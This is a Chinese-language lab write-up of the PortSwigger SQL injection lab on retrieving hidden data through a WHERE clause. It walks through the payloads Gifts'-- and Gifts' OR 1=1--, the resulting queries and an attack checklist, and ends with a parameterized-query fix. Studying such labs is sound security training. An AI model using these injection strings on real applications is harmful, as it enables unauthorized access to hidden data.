# 2026-12-04 PortSwigger Lab 1：WHERE 子句 SQL 注入

## 一、实验信息

- **实验名**：SQL injection vulnerability in WHERE clause allowing retrieval of hidden data
- **平台**：PortSwigger Web Security Academy
- **实验页**：`https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data`
- **难度**：Apprentice（入门）
- **工具**：仅用浏览器地址栏，未使用 Burp Suite

> 实验室网址是随机生成的一次性地址，30 分钟有效，过期后重新点 Access the lab 换一个。

## 二、正常请求

点击商品分类 **Gifts** 后，地址栏变成：

```
GET /filter?category=Gifts
```

后端大概执行：

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

`released = 1` 表示只显示已上架商品，未上架（`released = 0`）的商品被隐藏。

**实验目标：让隐藏商品显示出来。**

## 三、尝试 1：注释掉限制

### Payload

```
Gifts'--
```

解码后实际发送：

```
GET /filter?category=Gifts'--
```

### 拼接后的 SQL

```sql
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```

`--` 把后面的 `' AND released = 1` 注释掉，实际执行：

```sql
SELECT * FROM products WHERE category = 'Gifts'
```

### 结果

**商品数量变多了**（隐藏的 Gifts 商品出现了），但实验状态仍是 `Not solved`。

原因：只去掉了 `released` 限制，`category` 仍然是 `Gifts`，可见范围有限，没有满足实验判定条件。

### 注意

MySQL 里 `--` 后面必须跟一个空格（或控制字符）才被识别为注释。如果 `--` 直接跟字符串结束，可能不生效。

稳妥写法：

```
Gifts'-- 
```

（末尾有空格，URL 中为 `%20`）

## 四、尝试 2：让条件恒真（通过）

### Payload

```
Gifts' OR 1=1--
```

URL 编码后：

```
GET /filter?category=Gifts%27%20OR%201%3D1--
```

### 拼接后的 SQL

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

实际执行：

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1
```

### 结果

- 页面显示**全部商品**（不止 Gifts 分类）
- 顶部出现 `Congratulations, you solved the lab!`
- 右上角 `LAB` 标记变成绿色的 `Solved`

## 五、原理拆解

### 三个组成部分

| 片段 | 作用 |
|---|---|
| `'` | 闭合前面的字符串 `'Gifts` |
| `OR 1=1` | 让整个 `WHERE` 条件恒真 |
| `--` | 注释掉后面残留的 `' AND released = 1` |

### 两种思路的对比

| 思路 | Payload | 效果 |
|---|---|---|
| **注释**（删限制） | `Gifts'--` | 删掉 `AND released = 1`，只保留 `category = 'Gifts'` |
| **恒真**（绕过限制） | `Gifts' OR 1=1--` | 整个 `WHERE` 恒真，返回所有行 |

- **注释**适合：知道后面是什么条件，想精确删掉它
- **恒真**适合：不知道后面是什么，直接让整个条件失效

**实际测试中，两种都要试。**

### 为什么 `OR 1=1` 更强

`1=1` 永远成立，所以 `WHERE` 对每一行都为真，**所有记录都会返回**。

不管后面还有什么 `AND ...` 条件（只要被注释掉），都不影响结果。

## 六、完整攻击流程

```
1. 找到注入点：/filter?category=Gifts
2. 闭合字符串：加 '
3. 构造恒真条件：OR 1=1
4. 注释剩余部分：--
5. 观察结果：商品变多 + 实验判定 Solved
```

## 七、修复思路

后端应该用参数化查询：

```python
query = "SELECT * FROM products WHERE category = ? AND released = 1"
cur.execute(query, (category,))
```

`?` 是占位符，值通过第二个参数传入，数据库负责转义。

**输入的 `'` 不再是语法，只是数据。**

## 八、教训

1. 不用 Burp 也能做 SQL 注入实验——改 URL 参数就够了
2. `--` 是「删限制」，`OR 1=1` 是「绕过限制」，两种思路都要会
3. 看到商品变多 ≠ 实验通过，要看判定条件（这里是「显示未发布商品」）
4. MySQL 的 `--` 后面要跟空格，否则可能不生效
5. 实验室网址 30 分钟过期，注意时间

## 九、下一步

- 装 Burp Suite（下载中），学会拦截和改包
- 做下一个实验：UNION 注入读取其他表的数据
- 每天 1 个实验，保持节奏
